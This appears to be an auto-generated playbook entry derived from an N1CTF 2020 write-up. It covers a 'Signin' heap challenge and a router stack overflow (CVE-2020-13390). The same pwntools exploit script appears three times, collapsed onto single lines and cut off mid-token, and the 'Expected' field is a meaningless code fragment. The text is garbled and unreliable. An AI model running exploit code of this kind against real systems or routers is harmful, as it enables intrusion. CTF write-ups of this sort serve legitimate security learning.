# N1CTF 2020 Writeup

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-D53866EE28BE7AA6`
> Repository: r3kapig/writeup
> Original path: 20201020-n1ctf/README.md
> Source: https://github.com/r3kapig/writeup/blob/619a9df412a98292627d4be46010065fe09f50b5/20201020-n1ctf/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `rop`
**Platform:** 20201020 N 1 CTF
**Difficulty:** 

## Description

漏洞点在于vector的delete后没有清空指针，只是-8，并且没有校验边界，导致了可以一直执行delete操作导致越界。 from pwn import * context.log_level ='DEBUG' def menu(choice): r.sendlineafter('>>',str(choice)) def add(idx,num): menu(1) r.sendlineafter('dex',str(idx)) r.sendlineafter('ber',str(num)) def free(idx): menu(2) r.sendlineafter('dex',str(idx)) def show(idx): menu(3) r.sendlineafter('dex',str(idx)) def gd(cmd=''): gdb.attach(r,cmd) pause() libc=ELF('./libc.so') r=process('./signin') r=remote('{target_ip}',9990) for i in range(0x120): add(1,1) print 'stage 1' for i in range(0xea+1+0x139-3): free(1) print 'stage 2' show(1) r.recvuntil(':') leak=int(r.recvline(),10) print hex(leak) lbase=leak-96-0x10-libc.symbols['malloc_hook'] prin

## Concept

漏洞点在于vector的delete后没有清空指针，只是-8，并且没有校验边界，导致了可以一直执行delete操作导致越界。 from pwn import * context.log_level ='DEBUG' def menu(choice): r.sendlineafter('>>',str(choice)) def add(idx,num): menu(1) r.sendlineafter('dex',str(idx)) r.sendlineafter('ber',str(num)) def free(idx): menu(2) r.sendlineafter('dex',str(idx)) def show(idx): menu(3) r.sendlineafter('dex',str(idx)) def gd(cmd=''): gdb.attach(r,cmd) pause() libc=ELF('./libc.so') r=process('./signin') r=remote('{target_ip}',9990) for i in range(0x120): add(1,1) print 'stage 1' for i in range(0xea+1+0x139-3): free(1) print 'stage 2' show(1) r.recvuntil(':') leak=int(r.recvline(),10) print hex(leak) lbase=leak-96-0x10-libc.symbols['malloc_hook'] prin

## Objective

Reproduce the documented solution for N1CTF 2020 Writeup and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Signin

## Tools

curl, python, pwntools, gdb, radare2, pycryptodome, z3

## Phases

### analysis: Signin

漏洞点在于vector的delete后没有清空指针，只是-8，并且没有校验边界，导致了可以一直执行delete操作导致越界。 from pwn import * context.log_level ='DEBUG' def menu(choice): r.sendlineafter('>>',str(choice)) def add(idx,num): menu(1) r.sendlineafter('dex',str(idx)) r.sendlineafter('ber',str(num)) def free(idx): menu(2) r.sendlineafter('dex',str(idx)) def show(idx): menu(3) r.sendlineafter('dex',str(idx)) def gd(cmd=''): gdb.attach(r,cmd) pause() libc=ELF('./libc.so') r=process('./signin') r=remote('{target_ip}',9990) for i in range(0x120):

Documented artifact:
### escape
https://github.com/Mem2019/Mem2019.github.io/blob/master/codes/N1-escape.html

### babyrouter
CVE-2020-13390
entrys mitInterface 跟 page参数使用sprintf导致了栈溢出。
有00截断，但是调试的时候发现栈似乎不怎么变，所以直接硬编码栈地址试了下远程，直接成了

**Expected:** show(idx): menu(3) r.

## Source

- Repository: `r3kapig/writeup`
- Path: `20201020-n1ctf/README.md`
- Commit: `619a9df412a98292627d4be46010065fe09f50b5`
- URL: https://github.com/r3kapig/writeup/blob/619a9df412a98292627d4be46010065fe09f50b5/20201020-n1ctf/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
